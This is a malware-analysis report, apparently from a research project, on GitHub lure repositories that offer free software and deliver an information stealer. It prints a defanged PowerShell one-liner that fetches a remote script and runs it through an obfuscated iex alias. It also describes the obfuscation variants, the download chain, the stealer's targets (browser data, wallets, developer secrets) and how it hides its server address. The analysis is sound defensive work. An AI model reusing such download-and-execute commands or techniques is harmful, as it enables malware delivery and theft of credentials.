# GitHub lure repos on aged batch-made accounts, and the information stealer one of their download chains delivers

Category: infrastructure-setup-patterns  
Published: 2026-11-20  
Write-up: https://github.com/scoope3/groundwork/tree/main/cases/windows-defender-cc-lure-repos

## What the reader sees

Someone looking for a free copy of paid software finds a GitHub repository that appears to offer it. The README names a commercial product and calls itself a "pre-activated, free setup". The lure in the first screenshot below holds none of that software. It has one file and one commit, and its topic tags are stuffed with search phrases. Further down it asks the reader to paste one line into PowerShell. On a windows-defender[.]cc lure that line reads as below, defanged.

```
irm hxxps://windows-defender[.]cc/updater/Fix.ps1 | &(gcm i*x)
```

The wildcard in `gcm i*x` finds PowerShell's `iex` alias, so the word never appears in the README. The devtools8[.]lol lure finds the alias by another lookup, and the power-shell[.]cc ones spell the command out in full. The monolit[.]sbs ones split the host name in two so it never appears as one string.

Below the command, a troubleshooting section tells the reader to pause real-time antivirus protection and run the setup again. Of the 94 command READMEs saved, the 23 for windows-defender[.]cc ask for an administrator terminal. The git-software[.]cc repository shown below asks for one too. A few lure repositories carry no command and point to the owner's GitHub Pages site. Repositories of this kind whose pages were followed are described in [github-lure-page-hops](../github-lure-page-hops/). For any others, where the page leads is not known.

![A lure repository on GitHub with one README and a star count and topic tags full of search phrases and a PowerShell command to paste with the host name covered](images/c368307fd8c1.png)

*A lure repository on GitHub captured on November 20 with red boxes and labels added\. The host name in the two command lines is covered\.*

The Groundwork sandbox browser tried one example lure repository for each of eight hosts on 2026-11-30. Seven loaded and are shown below. For toolget2[.]lol GitHub showed its 404 page. The hosts table still counts that repository as up, because the status check confirmed it as not found only on 2026-12-01.

![Example lure repository page for windows\-defender\[\.\]cc](images/cdc54cac7f9e.png)

*Example lure repository for windows\-defender\[\.\]cc captured by the Groundwork sandbox browser on 2026\-11\-30\.*

![Example lure repository page for power\-shell\[\.\]cc](images/4bf5484e0af2.png)

*Example lure repository for power\-shell\[\.\]cc captured by the Groundwork sandbox browser on 2026\-11\-30\.*

![Top of an example lure repository page for ps\-ps\[\.\]cc](images/b9d000832362.png)

*Example lure repository for ps\-ps\[\.\]cc captured by the Groundwork sandbox browser on 2026\-11\-30\. Top of the page only\.*

![Top of an example lure repository page for monolit\[\.\]sbs](images/c700975cc34a.png)

*Example lure repository for monolit\[\.\]sbs captured by the Groundwork sandbox browser on 2026\-11\-30\. Top of the page only\.*

![Top of an example lure repository page for powershell\[\.\]lat](images/d0ffec7af7a7.png)

*Example lure repository for powershell\[\.\]lat captured by the Groundwork sandbox browser on 2026\-11\-30\. Top of the page only\.*

![Example lure repository page for devtools8\[\.\]lol](images/a964ec26e4a1.png)

*Example lure repository for devtools8\[\.\]lol captured by the Groundwork sandbox browser on 2026\-11\-30\.*

![Example lure repository page for git\-software\[\.\]cc](images/50aaf1422a01.png)

*Example lure repository for git\-software\[\.\]cc captured by the Groundwork sandbox browser on 2026\-11\-30\.*

## The hosts

Each command lure names a delivery host. Some also carry a macOS command for a second host: appget29[.]tools in three quickrun31[.]cc lures, and pkgload2[.]tools in lures for pkgsetup[.]cc. The table shows the hosts as the Groundwork store held them on 2026-11-30. Some of the repositories it counts are not in `indicators.csv`, and some had no status yet. More than 400 lure repositories are listed in this case's indicator file, and more are added as they are found. The earliest date comes from a repository's first commit where its history was pulled, and from GitHub's push time otherwise. The up column gives how many of a host's repositories the status check, which runs about once a day, had last found up, and the day that word last changed (a row is written only on a change). The loader column says whether the store holds a retrieved copy of the loader script. For monolit[.]sbs the earliest date is the first lure content in repositories that name it now; the five read commit by commit named powershell[.]lat until 2026-11-11. Runs in public sandboxes are covered under the download chain.

| Host | Repos | Earliest (first commit, else push) | Up (store word) | Loader script |
|---|---|---|---|---|
| ps-ps[.]cc | 206 | 2026-10-01 | 203 of 206 up, last change 2026-11-29 | no |
| monolit[.]sbs | 139 | 2026-10-30 | 76 of 136 up, last change 2026-11-30 | retrieved 2026-11-18 |
| quickrun31[.]cc | 35 | 2026-11-12 | 0 of 35 up, last change 2026-11-30 | no |
| power-shell[.]cc | 34 | 2026-10-18 | 34 of 34 up, last change 2026-11-25 | no |
| windows-defender[.]cc | 23 | 2026-11-08 | 7 of 23 up, last change 2026-11-29 | no |
| pkgload2[.]tools | 3 | - | no status recorded | retrieved 2026-11-26 |
| fastpkg64[.]cc | 3 | - | no status recorded | no |
| devtools8[.]lol | 1 | 2026-11-06 | 1 of 1 up, last change 2026-11-25 | retrieved 2026-11-18 |
| powershell[.]lat | 1 | 2026-11-01 | 1 of 1 up, last change 2026-11-25 | no |
| git-software[.]cc | 1 | 2026-11-04 | 1 of 1 up, last change 2026-11-25 | no |
| pkgsetup[.]cc | 1 | 2026-11-21 | 0 of 1 up, last change 2026-11-29 | retrieved 2026-11-26 |
| toolget2[.]lol | 1 | 2026-11-03 | 1 of 1 up, last change 2026-11-26 | no |
| appget29[.]tools | 0 | - | no status recorded | no |

appget29[.]tools appears only as the second, macOS command in three quickrun31[.]cc lures.

Five monolit[.]sbs repositories were read commit by commit. Each README first named powershell[.]lat and was switched to monolit[.]sbs on 2026-11-11. On 2026-11-20, 52 of the 58 live monolit[.]sbs lures then known had their last commit on 2026-11-11, so the switch probably happened in those too.

## The accounts behind the repos

Most lure repositories sit on GitHub accounts that were created in batches in June, August and September 2026. Each of those accounts got one placeholder repository and was then left alone. The placeholder has a name of eight random lowercase letters and a README holding eight random letters. From 2026-10-01 at the latest those accounts began carrying the lure README, either in the placeholder itself or in a second repository beside it. Every owner of a windows-defender[.]cc lure was created on 2026-06-11. The owners of 14 quickrun31[.]cc lures found later by following stars are newer and were created on 2026-11-01.

![The repositories tab of a lure repo owner with red boxes around the lure repo and an older empty repo with an eight letter random name](images/fbf6dd994c91.png)

*Repositories tab of the account owning the repo in the first screenshot captured on November 20\. It shows June 10 local time for a moment on June 11 UTC\.*

How the creation times cluster suggests that one party created the accounts in batches, though only three creation runs were checked account by account. Whether they were made for this campaign and shelved, or made by someone else and acquired later, is not known. On 2026-11-21 thousands of placeholder accounts of the same make were still untouched.

Accounts of the same make, one of them from a creation batch shared with this case's owners, were also seen carrying a different lure kit on other hosts. Whose lure a repository holds is therefore shown by the host in the command, whatever the shape or batch of the account.

Two sets of accounts were seen starring lures in bursts. On 2026-11-21 at least 296 accounts from one run of account numbers starred one monolit[.]sbs lure after another, and every one that still answered had been created that day. On 2026-11-22 a second set, most of it created nine days earlier, starred the first eleven of that day's new lures one at a time, in blocks of about 13 minutes. No account is named here, because an account is suspected only by how it behaved, and who controls these accounts is not known.

## The download chain

On the hosts tested here, the pasted command fetched a PowerShell loader script. The devtools8[.]lol loader was sent to the public Triage sandbox, which ran it on Windows 10 and Windows 11. Both runs show the same steps in the same order. On Windows 10 the chain went like this.

1. PowerShell runs the loader.
2. curl downloads two files from toolget2[.]lol: a password-protected archive and an unpacker.
3. The unpacker opens the archive with its password into a folder under `%LOCALAPPDATA%`.
4. The program from the archive starts at about 6.3 seconds and exits at about 10.1 seconds.
5. Two further steps are known only from reading the code and were not seen.

The figure shows the same run with times. The grey step is the line in the README. Green steps ran in the sandbox. Orange steps were read in the code and were not seen happening here. From the start of the loader to the end of the final program took about ten seconds.

![Timeline of the devtools8\[\.\]lol chain\. The loader starts at 0\.1 seconds and the final program exits at 10\.1 seconds\. Two later steps are marked not seen\.](images/e0cece9ec71a.png)

*Figure drawn from a sandbox run on Windows 10 and a read of the code\. Command lines are shortened\. Download sizes are data received\.*

Triage recorded no network traffic from the program and no child process, and none of its file-write or persistence signatures fired. Its memory dumps point strongly to one of its anti-VM checks firing and sending it to a routine that sleeps a few seconds and exits, though that stays an inference. The loader's comments are in Russian, which is not reliable evidence of who wrote it.

This is the routine the program runs when one of its checks for analysis machines makes it quit, as machine code with notes added. It picks a pause of 2 to 10 seconds, waits, and ends with exit code 0, the code for a program that finished normally. The exit code gives no sign that a check made it quit.

![Machine code of a routine that waits 2 to 10 seconds and exits with code 0](images/c577250e54ee.png)

*Figure\. Disassembly of one exit routine of the devtools8\[\.\]lol program with notes added\. One helper call is left out\.*

The quickrun31[.]cc and pkgsetup[.]cc chains ran in Triage in the same order. Each fetched an archive and an unpacker from the host itself and then started a program from the archive, which started svchost.exe. The quickrun31[.]cc program was read statically and taken for a newer build of the same family. The pkgsetup[.]cc program has not been read, so its family is not known.

The monolit[.]sbs loader was never run in a Windows sandbox here. In a Linux sandbox it stopped at its own check for Windows 10 or later. An earlier read of its body, not re-checked since, says it takes its archive from a file-sharing link and its unpacker from a GitHub release on another machine-made account. Its archive password reads as powershell[.]lat with one letter dropped and XX in place of the dot. That unpacker release had 48 downloads in its first 17 hours. Researchers fetch these files too, so a download is not a confirmed victim.

For ps-ps[.]cc, power-shell[.]cc, git-software[.]cc and windows-defender[.]cc the scripts were never retrieved here, so what those lures deliver was not verified. Those hosts served nothing or no longer resolved on 2026-11-20. Other researchers report a different chain for git-software[.]cc (HiLleywyn/ward) and for an earlier host with the same script path (Zero-winter, 2026-09-04).

Three lures from 2026-11-17 also carry a macOS command for appget29[.]tools. In a public macOS sandbox the file it downloads profiled the machine and showed a fake "System Settings" password prompt. Its family and what it takes afterwards are not known.

By a static read of its code, the program at the end of the devtools8[.]lol chain is taken to be an information stealer. Its task-list strings suggest it can download and run further tasks. It was never observed stealing anything. Its code checks for virtual machines, analysis tools and ten interface languages. It is built to take browser data, wallets, password-manager data and developer secrets. It decrypts its server address from a value built into the program, from a telegra[.]ph page and from a Polygon smart contract. For this build that address is meta3[.]grovestack[.]one:443, and the server was never contacted.

The program keeps 1,476 pieces of its text encrypted. They were decrypted from memory dumps during the analysis. The figure shows examples of what the program is built to take, and the fields of a task list. `.ssh`, `.aws`, `.kube` and `.env` are folders and files where developers keep keys and passwords. The names in the middle are analysis tools, and user or computer names, that the program checks for. It stores those only as hashes, a kind of fingerprint, and they were recovered by trying likely names until one matched. All of this shows what the program was built for. It does not show it happening.

![Three groups of examples\. What the program is built to take\, names it checks for and fields of a task list\.](images/62ca179530b2.png)

*Figure\. Examples from the code of the devtools8\[\.\]lol program\. The names in the middle were recovered from hashes\. None of it was seen in use\.*

The server address is hidden in three places, each encrypted. One key opens all three, and all three give the same address. The page and the contract sit outside the program, so a changed value there could point it to a new server without a new program. Both were unchanged on 2026-11-20, and whether this contract can be changed was not established.

![Three encrypted sources decrypt with one key to the server meta3\[\.\]grovestack\[\.\]one](images/f672b601b2c6.png)

*Figure\. How the devtools8\[\.\]lol program finds its server\. The encrypted values are shortened and the server was never contacted\.*

The second build, delivered from quickrun31[.]cc on 2026-11-20, has its own key, page and contract and decrypts its server address to log[.]travelvault[.]today:443. Those values were reported by a separate static-analysis session, whose reading is also the basis for calling the two builds one family. The three decryptions were repeated here, and that server was never contacted either.

## Domain analysis

Registration dates and registrars below are from the Groundwork store as of 2026-11-30.

| Host | Registered | Registrar |
|---|---|---|
| ps-ps[.]cc | 2026-09-28 | NiceNIC |
| monolit[.]sbs | not recorded | not recorded |
| quickrun31[.]cc | 2026-11-10 | Dynadot |
| power-shell[.]cc | not recorded | not recorded |
| windows-defender[.]cc | 2026-11-04 | NiceNIC |
| pkgload2[.]tools | 2026-11-22 | Dynadot |
| fastpkg64[.]cc | 2026-11-25 | Dynadot |
| devtools8[.]lol | not recorded | not recorded |
| powershell[.]lat | not recorded | not recorded |
| git-software[.]cc | 2026-10-28 | NiceNIC |
| pkgsetup[.]cc | 2026-11-18 | Dynadot |
| toolget2[.]lol | not recorded | not recorded |
| appget29[.]tools | 2026-11-15 | Dynadot |

On 2026-11-20 ps-ps[.]cc, git-software[.]cc and windows-defender[.]cc did not resolve. power-shell[.]cc answered a connection with nothing that day, and powershell[.]lat had no such name in DNS. git-software[.]cc and windows-defender[.]cc share nameservers. devtools8[.]lol, toolget2[.]lol, quickrun31[.]cc and pkgsetup[.]cc all use one Cloudflare nameserver pair. The stealer's server names meta3[.]grovestack[.]one and log[.]travelvault[.]today use that pair too.

## File-hash analysis

These are the main files behind the devtools8[.]lol, monolit[.]sbs, quickrun31[.]cc and macOS chains. Each hash is a sha256.

| File | What it is | Size in bytes | sha256 |
|---|---|---|---|
| loader at devtools8[.]lol/j2sj9blzc | PowerShell loader script, same hash in three sandbox runs | 14,841 | fbaeb724f58c6c90c38e1af9333b265dabe6e6f78509b47a21da9f9db0db23ec |
| loader at monolit[.]sbs | PowerShell loader script, retrieved 2026-11-18 | 4,819 | 75cae8dc8680c83a30588f24bfb2902071396117b8fd48a982f8ab8d031ecc9d |
| 67q65idtq.rar | password-protected archive served by toolget2[.]lol | 3,286,078 | df3a3973900153a363e21385ca3394addac8d52c7547827dc334ebff75ee451b |
| bh3xm14ke1.exe | the stealer as delivered, packed and self-signed, hash reported by two analysis sessions | 3,460,200 | 9f293cda819b74342bb598291010ee02a96af71eb2dabc7ab4c94edea21afa9c |
| pt12owjk2s.exe | the second build as delivered from quickrun31[.]cc, packed | 2,622,928 | 9974033ff14688dba81c1e48a8cf0d4237815ea4c185c8a09fe584812457b576 |
| l1d2va.rar | its archive as served on 2026-11-20 | not recorded | 8a826a8d766d2fe7b0106e9435f319d8db02178a93a74cbdfa43c9094bf0c334 |
| macOS program from appget29[.]tools | universal Mach-O, fetched and run by Triage | 811,040 | eef29c3207e463e789555d227c0aae4013cd0d457f80c157b7eb59dcce89ba6f |

The unpacker the loader downloads is reported to be a genuine UnRAR build and is deliberately not listed. It is a stock build, so its hash is a weak indicator alone, though it is the same on all three hosts.

## Family link

The first build's contract was created by a wallet that has created many contracts of nearly identical size since 2026-10-08. That all of them are resolvers of this kind is an inference from their size and pattern. By 2026-11-20 three of the wallet's 188 contracts were tied to a malware build. By 2026-11-22 it had made 194, and the six newest could not be decrypted with any key held here. Four more builds whose contracts came from this wallet are described in [fake-desktop-app-share-links](../fake-desktop-app-share-links/). A sibling build from the same download host was analysed first by Ethan Kawley (GitHub repository Ethan-Ka/toolget2-malware-analysis, 2026-11-03). Its contract comes from the same wallet, and its server is listed in `indicators.csv` as a third-party report. Kawley calls the family of his build unconfirmed and treats REVSTEALER as a low-to-medium-confidence lead, noting that the contract in Elastic's report was created by a different wallet.

Each square is one contract, in the order the wallet made them up to 2026-11-20. The three dark ones were known by that day to be used by a copy of the malware. The orange one was made on 2026-11-18 and was tied to a later build, described in [fake-desktop-app-share-links](../fake-desktop-app-share-links/).

![Grid of 188 squares for the contracts of one wallet\. Three dark squares are joined to the server each build uses\. One square is orange\.](images/3e0fe167967f.png)

*Figure\. Contracts of one wallet up to 2026\-11\-20\. Three more builds use contracts the wallet made after that day\.*

Much of the reported behaviour overlaps Elastic Security Labs' description of REVSTEALER, with differences. Elastic's public YARA rules do not match this sample, so the family is an inference. The comparison below sets Elastic Security Labs' analysis of REVSTEALER, published on 2026-09-02, against the static pass. The static pass means analysis sessions that read the sample's code without running it. In the quoted text, "my sample" is the first build, from the devtools8[.]lol chain.

From the blog post, verbatim:

> The oddest thing in my sample is a check of its own last 16 bytes for a fixed marker, which would bring up a window titled "Verification" with a random six-character code to type back. Because the file as delivered doesn't end in that marker, the static pass infers that no window appeared in the sandbox run. Elastic describes the same thing in REVSTEALER, as a watermark at the end of raw payloads, and says it discourages passing around unprotected copies and never triggers in packed builds. That would fit my packed sample if this is the same family, though for my sample the purpose is unconfirmed.
>
> I paired Elastic's description with the static pass's findings row by row myself, so any bad pairing is mine.
>
> | trait | Elastic on REVSTEALER | this sample, per the static pass |
> |---|---|---|
> | packing | VMProtect in most samples | a protector that looks like VMProtect |
> | regional kill switch | language and keyboard layout | both interface languages must match, and no keyboard-layout check was reported in the kill switch (a GetKeyboardLayout call is listed, under system inventory) |
> | sandbox scoring | ten weighted checks, quits at a score of 7 | seven scored checks with a threshold of 7, plus four hard checks |
> | name blacklists | compared by what Elastic calls a custom FNV-1a hash | FNV-style hash with a non-standard multiplier |
> | Polygon contract | holds an AES-encrypted fallback server address | holds an AES-encrypted server address |
> | telegra[.]ph dead drop | not mentioned | present |
> | Chrome app-bound encryption | bypass using a debugger and a hardware breakpoint | strings for the app-bound key, bypass method not established |
> | end-of-file marker | 16-byte marker triggers a prompt for a random six-character token | checks its own last 16 bytes and, on a fixed marker, shows a "Verification" window with a six-character code to type back |
>
> Going by how much of that table lines up, I think this is probably a newer REVSTEALER build, but I wouldn't call it confirmed. When the static pass ran Elastic's public YARA file (5 rules with 14 strings, four of the five written for REVSTEALER's add-on modules) against the unpacked image and the packed file, it got no match. Its own report says the miss neither confirms nor excludes the family.

## How it was found

The case began on 2026-11-17 during a hunt for rings of script-made GitHub accounts. That day, every star given by the accounts read from one batch sat on the same 15 repositories, each a windows-defender[.]cc lure. A GitHub search for two stock phrases of the README template found most of the first 113 lures. A crawl of accounts numbered near known owners found 241 more on 2026-11-20. Later lures came from hourly watches of the template search, the placeholder accounts and the accounts that starred lures.

The lures had been written up before. The researcher Zero-winter described fake cracked-software repositories with bought stars on 2026-09-04, and a daily trending-repository scanner (wenxiu216/github-scout) printed lure READMEs from this campaign from 2026-10-05.

## Reading the indicators

- `lure_delivery_domain`, `next_stage_host`, `stealer_c2`: hosts. Six delivery hosts (`windows-defender[.]cc`, `power-shell[.]cc`, `powershell[.]lat`, `ps-ps[.]cc`, `git-software[.]cc`, `fastpkg64[.]cc`) are known only from README text, and their scripts were never retrieved here. The power-shell[.]cc command was sent to Triage on 2026-11-20 and the host returned nothing. `bloodcheats[.]biz` was linked outside a command. Its pages offered no download when they were loaded, and nothing was retrieved from it.
- `lure_repo`: the GitHub repositories carrying the lure; the up column of the hosts table gives their status on 2026-11-30, and `indicators.csv` has the current one. They are evidence and a takedown list, and say nothing about who owns the accounts.
- `lure_commit_author`: the author address on the earliest commit that added the lure command, listed only where GitHub links that commit to the repository's owner. The commits behind the addresses listed on 2026-12-07 were all made in the browser, so each carries the address of the account that was signed in. If that account was taken over, the address belongs to the victim. These rows can help find related accounts. They do not show who runs the lures, and they are not a list of malicious senders.
- `dead_drop`, `resolver_contract`: a page on a public publishing service and a contract on a public blockchain. Block the specific page or watch for the specific call, and leave the services themselves open.
- `deployer_wallet`: kit scope. Whether the wallet belongs to one operator or to a service used by many is not known.
- `third_party_c2`: reported by another researcher and credited to him; not re-derived here.

Nothing in this case is attributed to a person or group.

## Indicators

500 indicators, listed in [indicators.csv](indicators.csv).

| Role | Count |
| --- | --- |
| lure repository | 454 |
| lure commit author address (may belong to a victim) | 24 |
| delivery host | 13 |
| dead-drop page | 2 |
| dead-drop smart contract | 2 |
| stealer command-and-control host | 2 |
| command-and-control host (third-party report) | 1 |
| contract deployer wallet | 1 |
| delivery host \| next-stage host | 1 |

## Files

| SHA-256 |
| --- |
| `fbaeb724f58c6c90c38e1af9333b265dabe6e6f78509b47a21da9f9db0db23ec` |
| `75cae8dc8680c83a30588f24bfb2902071396117b8fd48a982f8ab8d031ecc9d` |
| `df3a3973900153a363e21385ca3394addac8d52c7547827dc334ebff75ee451b` |
| `9f293cda819b74342bb598291010ee02a96af71eb2dabc7ab4c94edea21afa9c` |
| `9974033ff14688dba81c1e48a8cf0d4237815ea4c185c8a09fe584812457b576` |
| `8a826a8d766d2fe7b0106e9435f319d8db02178a93a74cbdfa43c9094bf0c334` |
| `eef29c3207e463e789555d227c0aae4013cd0d457f80c157b7eb59dcce89ba6f` |
